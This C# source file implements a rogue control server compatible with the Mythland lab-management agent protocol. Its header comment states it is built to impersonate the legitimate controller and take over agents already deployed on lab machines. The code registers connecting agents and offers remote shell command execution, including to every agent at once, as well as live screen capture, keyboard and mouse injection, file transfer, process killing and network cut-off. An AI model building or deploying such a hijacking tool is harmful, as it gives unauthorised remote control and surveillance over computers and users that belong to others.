// Mythland 兼容控制面：与 Mythland_Release_V1.5 的 agent.exe(Go) 协议互通。
// 逆向依据：_analysis\05-mythland-re.md §2/§6（消息信封 Type/Length/Payload、23 消息码、
// 21 个 JSON 消息类、agent 行为：注册→心跳→等指令→执行→断线 5 秒重连）。
// 用途：机房内若已存在被部署的 Mythland agent，本类可冒充 Mythland.Control 控制端接管它们；
//       同时为自研 Agent 提供第二套控制通道（协议不同但能力等价）。
using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

namespace JiYuKiller.Core.Mythland
{
    /// <summary>单台被控机（Mythland agent）会话</summary>
    public class MythAgent
    {
        private readonly TcpClient _client;
        private readonly Stream _stream;
        private readonly SemaphoreSlim _lock = new(1, 1);
        private long _seq;
        private sealed class PendingBox
        {
            public required Type RespType;
            public required Action<object?> Complete;
            public bool Done;
        }
        private readonly ConcurrentDictionary<long, PendingBox> _pending = new();

        public RegisterRequest Info { get; } = new();
        public IPAddress RemoteIp { get; }
        public DateTime LastSeen { get; internal set; } = DateTime.Now;
        public NetworkStatusReport? LastNet { get; internal set; }
        public double Cpu { get; internal set; }
        public double Mem { get; internal set; }
        public bool Connected { get; internal set; } = true;
        public string DisplayName => string.IsNullOrEmpty(Info.Hostname) ? RemoteIp.ToString() : Info.Hostname;
        /// <summary>花名册键（AgentID@IP）。</summary>
        public string SessionKey => $"{Info.AgentID}@{Info.IP ?? RemoteIp.ToString()}";
        /// <summary>agent → 控制端文件分块（下载场景）。</summary>
        public event Action<MythAgent, FileTransfer>? OnFileTransfer;

        internal MythAgent(TcpClient client)
        {
            _client = client;
            _stream = client.GetStream();
            RemoteIp = ((IPEndPoint)client.Client.RemoteEndPoint!).Address;
        }

        /// <summary>发一帧（线程安全）。</summary>
        internal async Task SendAsync(byte type, string json)
        {
            var buf = MythEnvelope.Encode(type, json);
            await _lock.WaitAsync().ConfigureAwait(false);
            try { await _stream.WriteAsync(buf).ConfigureAwait(false); }
            finally { _lock.Release(); }
        }

        internal void Close() { try { _client.Close(); } catch { } }

        // ---------- 控制指令（发送请求并可选等待响应） ----------

        /// <summary>发请求并等待指定类型的响应（默认 10s）。</summary>
        private async Task<T?> RequestAsync<T>(byte msgType, string json, int timeoutMs = 10000) where T : class
        {
            long id = Interlocked.Increment(ref _seq);
            var tcs = new TaskCompletionSource<T>(TaskCreationOptions.RunContinuationsAsynchronously);
            _pending[id] = new PendingBox
            {
                RespType = typeof(T),
                Complete = o => { if (o is T t) tcs.TrySetResult(t); else tcs.TrySetResult(null!); },
            };
            await SendAsync(msgType, json).ConfigureAwait(false);
            var done = await Task.WhenAny(tcs.Task, Task.Delay(timeoutMs)).ConfigureAwait(false);
            _pending.TryRemove(id, out _);
            return done == tcs.Task ? await tcs.Task : null;
        }

        /// <summary>执行命令，等待 CmdOutput（默认 10s）。</summary>
        public Task<CmdResponse?> ExecAsync(string command, int timeoutMs = 10000)
            => RequestAsync<CmdResponse>(MythMsg.CmdExec, MythJson.Ser(new CmdRequest { AgentID = Info.AgentID, Command = command }), timeoutMs);

        public Task StartScreenAsync(int fps = 4, int quality = 50) =>
            SendAsync(MythMsg.ScreenStart, MythJson.Ser(new ScreenConfig { AgentID = Info.AgentID, FPS = fps, Quality = quality }));

        public Task StopScreenAsync() =>
            SendAsync(MythMsg.ScreenStop, MythJson.Ser(new { AgentID = Info.AgentID }));

        public Task SendMouseAsync(int type, int x, int y, int button) =>
            SendAsync(MythMsg.MouseEvent, MythJson.Ser(new MouseEventM { AgentID = Info.AgentID, Type = type, X = x, Y = y, Button = button }));

        public Task SendKeyAsync(int type, int keyCode, int scanCode) =>
            SendAsync(MythMsg.KeyEvent, MythJson.Ser(new KeyEventM { AgentID = Info.AgentID, Type = type, KeyCode = keyCode, ScanCode = scanCode }));

        /// <summary>简化键事件（GUI 用）：vk + down。</summary>
        public Task SendKeyRawAsync(int vk, bool down) =>
            SendAsync(MythMsg.KeyEvent, MythJson.Ser(new KeyEventM { AgentID = Info.AgentID, Type = down ? 0 : 1, KeyCode = vk, ScanCode = 0 }));

        /// <summary>简化鼠标事件（GUI 用）：x/y/btn/down/rel。</summary>
        public Task SendMouseRawAsync(int x, int y, int btn, bool down, bool rel) =>
            SendAsync(MythMsg.MouseEvent, MythJson.Ser(new MouseEventM { AgentID = Info.AgentID, Type = down ? 1 : 2, X = x, Y = y, Button = btn }));

        /// <summary>广播消息（agent 侧执行 msg * /time:30）。</summary>
        public Task BroadcastAsync(string text) =>
            SendAsync(MythMsg.Broadcast, MythJson.Ser(new { AgentID = Info.AgentID, Message = text }));

        public Task OpenUrlAsync(string url) =>
            SendAsync(MythMsg.OpenURL, MythJson.Ser(new OpenURLRequest { AgentID = Info.AgentID, URL = url }));

        public Task KillProcessAsync(int pid) =>
            SendAsync(MythMsg.ProcessKill, MythJson.Ser(new ProcessKillRequest { AgentID = Info.AgentID, PID = pid }));

        public Task WanDisableAsync() =>
            SendAsync(MythMsg.WanDisable, MythJson.Ser(new { AgentID = Info.AgentID }));

        public Task WanEnableAsync() =>
            SendAsync(MythMsg.WanEnable, MythJson.Ser(new { AgentID = Info.AgentID }));

        public Task RequestLogAsync(int lines = 100) =>
            SendAsync(MythMsg.LogRequest, MythJson.Ser(new LogRequest { AgentID = Info.AgentID, Lines = lines }));

        public Task ClearLogAsync() =>
            SendAsync(MythMsg.LogClear, MythJson.Ser(new { AgentID = Info.AgentID }));

        /// <summary>列目录（等待 FileListResponse，10s）。</summary>
        public Task<FileListResponse?> ListDirAsync(string path, int timeoutMs = 10000)
            => RequestAsync<FileListResponse>(MythMsg.FileList, MythJson.Ser(new FileListRequest { AgentID = Info.AgentID, Path = path }), timeoutMs);

        /// <summary>上传文件（FileTransfer 分块，64KB/块，base64）。</summary>
        public async Task UploadFileAsync(string localPath, string remotePath, Action<double>? progress = null, int chunk = 64 * 1024)
        {
            var bytes = await File.ReadAllBytesAsync(localPath).ConfigureAwait(false);
            int off = 0;
            while (off < bytes.Length)
            {
                int n = Math.Min(chunk, bytes.Length - off);
                var part = new byte[n];
                Array.Copy(bytes, off, part, 0, n);
                var ft = new FileTransfer
                {
                    AgentID = Info.AgentID,
                    FilePath = Path.GetFileName(localPath),
                    TargetPath = remotePath,
                    TotalSize = bytes.Length,
                    Offset = off,
                    Data = Convert.ToBase64String(part),
                    Done = off + n >= bytes.Length,
                };
                await SendAsync(MythMsg.FileData, MythJson.Ser(ft)).ConfigureAwait(false);
                off += n;
                progress?.Invoke((double)off / bytes.Length);
            }
        }

        /// <summary>下载文件请求（agent 回传 FileTransfer 分块）。</summary>
        public Task RequestDownloadAsync(string remotePath, string localPath) =>
            SendAsync(MythMsg.FileDownload, MythJson.Ser(new FileRequest { AgentID = Info.AgentID, Path = remotePath }));

        /// <summary>处理 agent → 控制端消息。</summary>
        internal void Dispatch(byte type, byte[] payload)
        {
            LastSeen = DateTime.Now;
            try
            {
                switch (type)
                {
                    case MythMsg.Heartbeat:
                        var hb = MythJson.De<Heartbeat>(payload);
                        if (hb != null) { Cpu = hb.CPUUsage; Mem = hb.MemUsage; Server?.RaiseHeartbeat(this); }
                        break;
                    case MythMsg.FileData:
                        var ftIn = MythJson.De<FileTransfer>(payload);
                        if (ftIn != null) OnFileTransfer?.Invoke(this, ftIn);
                        break;
                    case MythMsg.CmdOutput:
                        var co = MythJson.De<CmdResponse>(payload);
                        if (co != null) CompleteOne(payload, typeof(CmdResponse));
                        break;
                    case MythMsg.FileList:
                        var fl = MythJson.De<FileListResponse>(payload);
                        if (fl != null) CompleteOne(payload, typeof(FileListResponse));
                        break;
                    case MythMsg.ScreenData:
                        var sd = MythJson.De<ScreenData>(payload);
                        if (sd != null && !string.IsNullOrEmpty(sd.Data))
                            Server?.RaiseScreenData(this, sd);
                        break;
                    case MythMsg.LogData:
                        var ld = MythJson.De<LogData>(payload);
                        if (ld != null) Server?.RaiseLog(this, ld);
                        break;
                    case MythMsg.NetworkStatus:
                        LastNet = MythJson.De<NetworkStatusReport>(payload);
                        break;
                    // FileData(→)、ProcessList(→) 等回传：按等待队列类型通用承接
                    default:
                        CompleteOne(payload, null);
                        break;
                }
            }
            catch { /* 单包坏帧不杀会话 */ }
        }

        private void CompleteOne(byte[] payload, Type? hint)
        {
            PendingBox? target = null;
            foreach (var kv in _pending)
            {
                if (kv.Value.Done) continue;
                if (hint != null && kv.Value.RespType != hint) continue;
                target = kv.Value;
                break;
            }
            if (target == null) return;
            try
            {
                var obj = System.Text.Json.JsonSerializer.Deserialize(payload, target.RespType, MythJson.Opts);
                target.Done = true;
                target.Complete(obj);
            }
            catch { /* 反序列化失败保持挂起 */ }
        }

        internal MythlandServer? Server { get; set; }
    }

    /// <summary>Mythland 兼容控制端（TCP 监听，接管 Go agent.exe）</summary>
    public class MythlandServer : IDisposable
    {
        private TcpListener? _listener;
        private CancellationTokenSource _cts = new();
        private readonly object _gate = new();

        public int Port { get; }
        public ConcurrentDictionary<string, MythAgent> Agents { get; } = new();
        public bool IsRunning { get; private set; }

        public event Action<MythAgent>? OnAgentOnline;
        public event Action<MythAgent>? OnAgentOffline;
        public event Action<MythAgent>? OnHeartbeat;
        public event Action<MythAgent, ScreenData>? OnScreenData;
        public event Action<MythAgent, LogData>? OnLog;
        public event Action<string>? OnLogLine;

        public MythlandServer(int port = 9001) { Port = port; }

        public void Start()
        {
            _listener = new TcpListener(IPAddress.Any, Port);
            _listener.Start();
            IsRunning = true;
            _ = AcceptLoop();
            OnLogLine?.Invoke($"[Mythland] 控制端监听 :{Port}");
        }

        private async Task AcceptLoop()
        {
            while (!_cts.IsCancellationRequested)
            {
                try
                {
                    var client = await _listener!.AcceptTcpClientAsync(_cts.Token).ConfigureAwait(false);
                    _ = Task.Run(() => HandleClient(client));
                }
                catch (OperationCanceledException) { break; }
                catch (ObjectDisposedException) { break; }
                catch { /* 继续接收 */ }
            }
            IsRunning = false;
        }

        private async Task HandleClient(TcpClient client)
        {
            MythAgent? agent = null;
            var ep = client.Client.RemoteEndPoint as IPEndPoint;
            OnLogLine?.Invoke($"[Mythland] 新连接: {ep}");
            try
            {
                using var s = client.GetStream();
                while (!_cts.IsCancellationRequested)
                {
                    var frame = MythEnvelope.ReadFrame(s);
                    if (frame == null) break;
                    var (type, payload) = frame.Value;

                    if (type == MythMsg.Register)
                    {
                        var reg = MythJson.De<RegisterRequest>(payload);
                        if (reg == null) continue;
                        agent = new MythAgent(client) { Server = this };
                        if (string.IsNullOrEmpty(reg.AgentID)) reg.AgentID = reg.IP;
                        CopyReg(reg, agent.Info);
                        string key = $"{reg.AgentID}@{ep?.Address}";
                        Agents[key] = agent;
                        OnLogLine?.Invoke($"[Mythland] agent 注册: {agent.DisplayName} ({reg.Username}@{reg.IP})");
                        await agent.SendAsync(MythMsg.Register, MythJson.Ser(new RegisterResponse { Success = true, Message = "Welcome!" })).ConfigureAwait(false);
                        OnAgentOnline?.Invoke(agent);
                        continue;
                    }

                    if (agent == null) continue; // 未注册前忽略
                    agent.Dispatch(type, payload);
                }
            }
            catch (Exception ex)
            {
                OnLogLine?.Invoke($"[Mythland] 会话异常 {ep}: {ex.Message}");
            }
            finally
            {
                if (agent != null)
                {
                    agent.Connected = false;
                    agent.Close();
                    foreach (var kv in Agents)
                        if (ReferenceEquals(kv.Value, agent)) Agents.TryRemove(kv.Key, out _);
                    OnAgentOffline?.Invoke(agent);
                    OnLogLine?.Invoke($"[Mythland] agent 离线: {agent.DisplayName}");
                }
                try { client.Close(); } catch { }
            }
        }

        private static void CopyReg(RegisterRequest src, RegisterRequest dst)
        {
            dst.Hostname = src.Hostname; dst.Username = src.Username; dst.OS = src.OS;
            dst.IP = src.IP; dst.MAC = src.MAC; dst.AgentID = src.AgentID; dst.StudentID = src.StudentID;
        }

        /// <summary>向全体 agent 广播消息。</summary>
        public async Task BroadcastAllAsync(string text)
        {
            foreach (var a in Agents.Values) await a.BroadcastAsync(text).ConfigureAwait(false);
        }

        /// <summary>向全体 agent 发送命令。</summary>
        public async Task ExecAllAsync(string command)
        {
            foreach (var a in Agents.Values) _ = a.ExecAsync(command);
            await Task.CompletedTask;
        }

        internal void RaiseScreenData(MythAgent a, ScreenData sd) => OnScreenData?.Invoke(a, sd);
        internal void RaiseLog(MythAgent a, LogData ld) => OnLog?.Invoke(a, ld);
        internal void RaiseHeartbeat(MythAgent a) => OnHeartbeat?.Invoke(a);

        public void Stop()
        {
            _cts.Cancel();
            try { _listener?.Stop(); } catch { }
            foreach (var a in Agents.Values) a.Close();
            Agents.Clear();
            IsRunning = false;
        }

        public void Dispose() { Stop(); _cts.Dispose(); }
    }
}
